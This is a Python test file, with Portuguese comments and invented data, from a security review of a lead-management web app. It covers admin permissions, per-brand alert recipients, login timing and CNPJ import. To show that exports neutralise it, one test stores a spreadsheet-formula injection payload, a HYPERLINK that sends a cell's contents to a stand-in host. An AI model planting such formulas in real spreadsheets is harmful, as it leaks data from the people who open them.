"""Revisão de 04/12/2026, passo sdr-c2 (Administração, login, regras do WhatsApp e planilhas). Dados inventados.

- Regras de envio do WhatsApp: o WhatsApp Leads guarda uma regra só, que vale para os números de todas as marcas; só o
  Admin Master muda. Os administradores das marcas (também os da AR MS) só veem.
- Exportações CSV e Excel: texto que começa com =, +, -, @ (ou tabulação) sai como texto, nunca como fórmula (o nome
  de um cliente indicado pelo portal do parceiro virava uma fórmula ativa no Excel de quem exportou).
- Configurações > Integrações: quem é de uma marca vê, e manda o e-mail de teste para, só os administradores dela (via
  os e-mails internos da plataforma e mandava o teste para eles).
- Login: com um e-mail sem conta, a senha também é conferida (a resposta levava bem menos tempo e revelava quais
  e-mails têm conta).
- Configurações > Usuários: o e-mail de uma pessoa de outra marca dá um aviso (dava erro 500).
- Importar leads: o CNPJ que o Excel guardou como número (sem o zero da frente) volta a ter 14 dígitos.
"""

import csv
import html
import io
import re
import time

import pytest
from fastapi.testclient import TestClient
from openpyxl import Workbook, load_workbook
from sqlalchemy import delete, func, select

from app import config, planilhas, seguranca
from app.banco import gravar_config, sessao
from app.integracoes import email_smtp, whatsapp_leads
from app.main import app
from app.modelos import Cliente, ComandoWhatsApp, Configuracao, Lead, TentativaErrada, Tenant, Usuario
from app.rotas import auth
from app.seguranca import limite_pedidos, limite_pessoa, resumir_senha
from conftest import csrf_de

SENHA = "senhaRevisaoC2"
TOKEN_PONTE = "token-da-ponte-revisao-c2"
EMAIL_DO_MASTER = "admin@teste.com.br"  # o do primeiro acesso (conftest)
LISTA_DA_PLATAFORMA = "equipe.interna.revc2@exemplo.com.br"  # Configurações > Geral > quem recebe os avisos
SEM_CONTA = "ninguem.revc2@exemplo.com.br"
# administradores que não são o Admin Master: um de uma marca parceira e um da AR MS
PESSOAS = {"certy": ("admin.certy.revc2@exemplo.com.br", "grupo-certy"),
           "ms": ("admin.ms.revc2@exemplo.com.br", "ms")}
BOTAO_REGRAS = '<button class="btn btn-primario">Salvar regras</button>'


def _zerar_limites():
    for limite in (limite_pedidos, limite_pessoa):
        for k in list(limite._eventos):
            limite.zerar(k)


def _entrar(chave: str) -> TestClient:
    _zerar_limites()
    c = TestClient(app)
    c.post("/login", data={"csrf": csrf_de(c.get("/login").text), "email": PESSOAS[chave][0], "senha": SENHA})
    assert c.get("/minha-conta").url.path == "/minha-conta", f"não entrou como {chave}"
    return c


def _texto(resposta) -> str:
    return html.unescape(resposta.text)


@pytest.fixture(scope="module")
def pessoas(cliente):
    with sessao() as db:
        ars = dict(db.execute(select(Tenant.slug, Tenant.id)).all())
        ids = {}
        for chave, (email, ar) in PESSOAS.items():
            u = Usuario(nome=f"Admin {chave} Revisao C2", email=email, perfil="admin", senha_hash=resumir_senha(SENHA),
                        tenant_id=ars[ar])
            db.add(u)
            db.flush()
            ids[chave] = u.id
        ids["ars"] = ars
    yield ids
    with sessao() as db:  # sem administradores a mais nos avisos dos outros testes
        for u in db.execute(select(Usuario).where(Usuario.id.in_([ids[k] for k in PESSOAS]))).scalars():
            u.ativo = False


@pytest.fixture()
def ponte(monkeypatch):
    """A ponte com o WhatsApp Leads ligada (como no servidor), só durante o teste. Devolve o último pedido de antes."""
    monkeypatch.setattr(config, "WHATSAPP_PONTE", True)
    monkeypatch.setattr(config, "WHATSAPP_PONTE_TOKEN", TOKEN_PONTE)
    whatsapp_leads._cache["status"] = None
    with sessao() as db:
        ultimo = db.execute(select(func.max(ComandoWhatsApp.id))).scalar() or 0
    yield ultimo
    whatsapp_leads._cache["status"] = None
    with sessao() as db:
        db.execute(delete(ComandoWhatsApp).where(ComandoWhatsApp.id > ultimo))
        db.execute(delete(Configuracao).where(Configuracao.chave == "wl_status"))


# ---------------------------------------------------------------- regras de envio do WhatsApp (sdr-seguranca-3)

def test_so_o_admin_master_muda_as_regras_de_envio_do_whatsapp(cliente, pessoas, ponte):
    cab = {"x-token": TOKEN_PONTE}
    status = {"conectado": True, "tipo": "qr", "estado": "Conectado", "estado_codigo": "conectado", "numero": "x",
              "regras": {"intervalo_min_seg": "8", "intervalo_max_seg": "20", "limite_diario": "200",
                         "horario_inicio": "08:00", "horario_fim": "20:00", "palavras_sair": "SAIR"}}
    assert cliente.post("/api/ponte/troca", json={"status": status}, headers=cab).status_code == 200
    # o que um administrador de marca mandaria: valores válidos, que valeriam para os números de todas as marcas
    das_marcas = {"intervalo_min_seg": "1", "intervalo_max_seg": "1", "limite_diario": "1000",
                  "horario_inicio": "00:00", "horario_fim": "23:59", "palavras_sair": ""}
    for chave in PESSOAS:
        c = _entrar(chave)
        tela = c.get("/whatsapp").text
        assert "Regras de envio" in tela and 'name="intervalo_min_seg" value="8" disabled' in tela, chave  # só vê
        assert BOTAO_REGRAS not in tela and "aqui você só vê as regras" in tela, chave
        r = c.post("/whatsapp/comando", data={"csrf": csrf_de(tela), "acao": "salvar_regras", **das_marcas})
        assert "só o Admin Master muda" in _texto(r), chave
    with sessao() as db:  # nenhum pedido foi para a fila da ponte
        assert db.execute(select(ComandoWhatsApp.acao).where(ComandoWhatsApp.id > ponte)).scalars().all() == []

    # o Admin Master muda, e o pedido vai pela ponte para o WhatsApp Leads
    tela = cliente.get("/whatsapp").text
    assert BOTAO_REGRAS in tela and 'value="8" disabled' not in tela
    do_master = {"intervalo_min_seg": "37", "intervalo_max_seg": "61", "limite_diario": "45",
                 "horario_inicio": "08:30", "horario_fim": "19:00", "palavras_sair": "SAIR, PARAR"}
    r = cliente.post("/whatsapp/comando", data={"csrf": csrf_de(tela), "acao": "salvar_regras", **do_master})
    assert r.status_code == 200 and "só o Admin Master muda" not in _texto(r)
    pedidos = cliente.post("/api/ponte/troca", json={"status": status}, headers=cab).json()["comandos"]
    assert [p["dados"] for p in pedidos if p["acao"] == "salvar_regras"] == [do_master]


# ---------------------------------------------------------------- fórmula na exportação (sdr-seguranca-4, sdr-telas-3)

def test_exportacoes_gravam_como_texto_o_que_parece_formula(cliente):
    # direto nas funções: o texto vira só texto; números (também os negativos, como os dias do Vencimentos) e datas
    # continuam como estão
    aba = load_workbook(io.BytesIO(planilhas.gerar_xlsx("Teste", ["Nome", "Dias", "Telefone"], [
        ["=1+2", -5, "+5581999990000"], ["@SOMA(A1)", 3, "Recife"]]))).active
    assert (aba["A2"].value, aba["A2"].data_type) == ("=1+2", "s")
    assert (aba["B2"].value, aba["B2"].data_type) == (-5, "n")
    assert aba["C2"].data_type == "s" and aba["A3"].data_type == "s"
    texto = planilhas.gerar_csv(["Nome", "Dias", "Valor"], [["=1+2", -5, -1.5], ["\t=1+2", 0, "+55 81"],
                                                          ["Escritório Normal", 2, "-"]]).decode("utf-8-sig")
    linhas = list(csv.reader(io.StringIO(texto), delimiter=";"))
    assert linhas[1:] == [["'=1+2", "-5", "-1,50"], ["'\t=1+2", "0", "'+55 81"], ["Escritório Normal", "2", "'-"]]

    # pela tela: um cliente indicado pelo portal com uma fórmula no nome
    nome = '=HYPERLINK("https://exemplo.com.br/?d="&B2,"Abrir")'
    with sessao() as db:
        indicado = Cliente(nome=nome, contato="Contato Revisao C2")
        db.add(indicado)
        db.flush()
        cid = indicado.id
    try:
        planilha = load_workbook(io.BytesIO(cliente.get("/exportar/clientes.xlsx").content)).active
        celulas = [c for c in planilha["A"] if c.value == nome]
        assert len(celulas) == 1 and celulas[0].data_type == "s"
        texto = cliente.get("/exportar/clientes.csv").content.decode("utf-8-sig")
        assert [l[0] for l in csv.reader(io.StringIO(texto), delimiter=";") if nome in l[0]] == ["'" + nome]
    finally:
        with sessao() as db:
            db.execute(delete(Cliente).where(Cliente.id == cid))


# ---------------------------------------------------------------- quem recebe os avisos (sdr-seguranca-5)

def test_marca_ve_e_manda_o_teste_dos_avisos_so_para_os_administradores_dela(cliente, pessoas, monkeypatch):
    enviados = []
    monkeypatch.setattr(email_smtp, "configurado", lambda: True)
    monkeypatch.setattr(email_smtp, "enviar", lambda para, assunto, corpo, **_: enviados.append(para))
    with sessao() as db:
        gravar_config(db, "alertas_emails", LISTA_DA_PLATAFORMA)
        admins_da_certy = {u.email for u in db.execute(select(Usuario).where(
            Usuario.perfil == "admin", Usuario.tenant_id == pessoas["ars"]["grupo-certy"])).scalars()}
    try:
        c = _entrar("certy")
        pagina = _texto(c.get("/configuracoes?aba=integracoes"))
        recebem = re.search(r"Recebem: (.*?)</p>", pagina, re.S).group(1)
        assert PESSOAS["certy"][0] in recebem and "os administradores da sua empresa" in recebem
        for de_fora in (LISTA_DA_PLATAFORMA, EMAIL_DO_MASTER, PESSOAS["ms"][0]):
            assert de_fora not in pagina, de_fora
        r = c.post("/configuracoes/alertas/teste", data={"csrf": csrf_de(pagina)})
        assert "E-mail de teste enviado para" in _texto(r) and LISTA_DA_PLATAFORMA not in _texto(r)
        assert PESSOAS["certy"][0] in enviados and set(enviados) <= admins_da_certy

        # o Admin Master continua vendo a lista da plataforma e mandando o teste para ela
        enviados.clear()
        pagina = _texto(cliente.get("/configuracoes?aba=integracoes"))
        assert LISTA_DA_PLATAFORMA in re.search(r"Recebem: (.*?)</p>", pagina, re.S).group(1)
        cliente.post("/configuracoes/alertas/teste", data={"csrf": csrf_de(pagina)})
        assert enviados == [LISTA_DA_PLATAFORMA]
    finally:
        with sessao() as db:
            gravar_config(db, "alertas_emails", "")


# ---------------------------------------------------------------- tempo do login (sdr-seguranca-7)

def test_login_com_email_sem_conta_confere_a_senha_e_leva_o_mesmo_tempo(pessoas, monkeypatch):
    conferidas = []
    original = auth.senha_confere
    monkeypatch.setattr(auth, "senha_confere",
                        lambda senha, guardado: conferidas.append(guardado) or original(senha, guardado))
    with sessao() as db:
        ultima_tentativa = db.execute(select(func.max(TentativaErrada.id))).scalar() or 0
    c = TestClient(app)

    def tentar(email: str) -> float:
        _zerar_limites()
        dados = {"csrf": csrf_de(c.get("/login").text), "email": email, "senha": "senhaErrada123"}
        inicio = time.perf_counter()
        r = c.post("/login", data=dados)
        demorou = time.perf_counter() - inicio
        assert r.status_code == 401 and "E-mail ou senha incorretos." in _texto(r)
        return demorou

    try:
        tentar(SEM_CONTA)
        # a senha foi conferida contra um resumo com as mesmas voltas das senhas de verdade (o mesmo trabalho)
        assert len(conferidas) == 1 and conferidas[0].split("$")[1] == str(seguranca.ITERACOES)
        com_conta, sem_conta = [], []
        for _ in range(3):  # intercalados: o computador ocupado pesa igual nos dois (até 4 erros: sem a trava)
            com_conta.append(tentar(PESSOAS["ms"][0]))
            sem_conta.append(tentar(SEM_CONTA))
        # antes: o e-mail sem conta respondia em cerca de 1/5 do tempo (não calculava o PBKDF2)
        assert min(sem_conta) > 0.5 * min(com_conta), (com_conta, sem_conta)
    finally:
        with sessao() as db:
            db.execute(delete(TentativaErrada).where(TentativaErrada.id > ultima_tentativa))


# ---------------------------------------------------------------- e-mail de outra marca (sdr-seguranca-8)

def test_email_de_pessoa_de_outra_marca_da_aviso_e_nao_erro(pessoas):
    c = _entrar("certy")
    base = {"csrf": csrf_de(c.get("/configuracoes?aba=usuarios").text), "nome": "Pessoa Nova Revisao C2",
            "perfil": "vendedor", "senha": "SenhaNova123", "ativo": "on"}
    with sessao() as db:
        antes = db.execute(select(func.count()).select_from(Usuario)).scalar_one()
    r = c.post("/configuracoes/usuarios/0", data={**base, "email": PESSOAS["ms"][0]})  # já é de uma pessoa da AR MS
    assert r.status_code == 200
    assert "Este e-mail já é usado no sistema. Fale com o suporte da plataforma." in _texto(r)
    assert "AR MS" not in _texto(r) and "Admin ms Revisao C2" not in _texto(r)  # não diz de quem nem de qual marca
    with sessao() as db:
        assert db.execute(select(func.count()).select_from(Usuario)).scalar_one() == antes
    # com um e-mail livre salva na marca dela; o repetido da própria marca tem o aviso de sempre
    livre = "pessoa.nova.revc2@exemplo.com.br"
    try:
        assert "Usuário salvo." in _texto(c.post("/configuracoes/usuarios/0", data={**base, "email": livre}))
        assert "Já existe um usuário com esse e-mail." in _texto(
            c.post("/configuracoes/usuarios/0", data={**base, "email": livre}))
        with sessao() as db:
            assert db.execute(select(Usuario.tenant_id).where(Usuario.email == livre)).scalar_one() == \
                pessoas["ars"]["grupo-certy"]
    finally:
        with sessao() as db:
            for u in db.execute(select(Usuario).where(Usuario.email == livre)).scalars():
                u.ativo = False


# ---------------------------------------------------------------- CNPJ como número no Excel (sdr-telas-11)

def test_importar_leads_do_excel_com_o_cnpj_guardado_como_numero(cliente):
    livro = Workbook()
    aba = livro.active
    aba.append(["Empresa", "CNPJ", "Cidade", "UF"])
    aba.append(["Escritorio Um Zero Revisao C2", 9876543000141, "Recife", "PE"])      # 09.876.543/0001-41
    aba.append(["Escritorio Dois Zeros Revisao C2", 987654000150, "Recife", "PE"])    # 00.987.654/0001-50
    arquivo = io.BytesIO()
    livro.save(arquivo)
    _zerar_limites()
    csrf = csrf_de(cliente.get("/leads/importar").text)
    r = cliente.post("/leads/importar", data={"csrf": csrf, "origem": "Teste Revisao C2"},
                     files={"arquivo": ("leads.xlsx", io.BytesIO(arquivo.getvalue()),
                                        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet")})
    assert r.status_code == 200 and "CNPJ inválido" not in _texto(r)
    with sessao() as db:
        cnpjs = dict(db.execute(select(Lead.empresa, Lead.cnpj).where(Lead.origem == "Teste Revisao C2")).all())
    assert cnpjs == {"Escritorio Um Zero Revisao C2": "09.876.543/0001-41",
                     "Escritorio Dois Zeros Revisao C2": "00.987.654/0001-50"}
    # o CSV salvo pelo Excel traz o mesmo número como texto; na planilha de vencimentos, 11 dígitos são um CPF
    assert planilhas.mapear({"CNPJ": "9876543000141"}, planilhas.SINONIMOS_LEAD)["cnpj"] == "09876543000141"
    assert planilhas.mapear({"CPF/CNPJ": 12345678909}, planilhas.SINONIMOS_CERTIFICADO)["cnpj"] == "12345678909"
    assert planilhas.mapear({"CNPJ": "123"}, planilhas.SINONIMOS_LEAD)["cnpj"] == "123"  # continua inválido
